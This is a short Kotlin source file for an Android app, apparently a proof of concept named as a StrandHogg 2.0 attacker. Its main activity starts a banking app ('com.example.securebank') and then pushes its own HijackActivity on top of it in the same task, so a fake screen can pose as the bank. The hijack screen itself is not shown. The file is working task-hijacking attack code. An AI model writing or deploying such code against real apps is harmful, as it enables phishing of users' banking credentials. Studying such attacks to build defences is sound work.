package com.example.strandhogg_2_attacker

import android.content.ComponentName
import android.content.Intent
import android.os.Bundle
import androidx.activity.ComponentActivity

private const val VICTIM_PACKAGE = "com.example.securebank"
private const val VICTIM_ACTIVITY = "com.example.securebank.MainActivity"

class MainActivity : ComponentActivity() {
    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)

        val victimIntent = Intent().apply {
            component = ComponentName(VICTIM_PACKAGE, VICTIM_ACTIVITY)
            addFlags(Intent.FLAG_ACTIVITY_NEW_TASK)
        }
        val hijackIntent = Intent(this, HijackActivity::class.java)

        startActivities(arrayOf(victimIntent, hijackIntent))
        finish()
    }
}
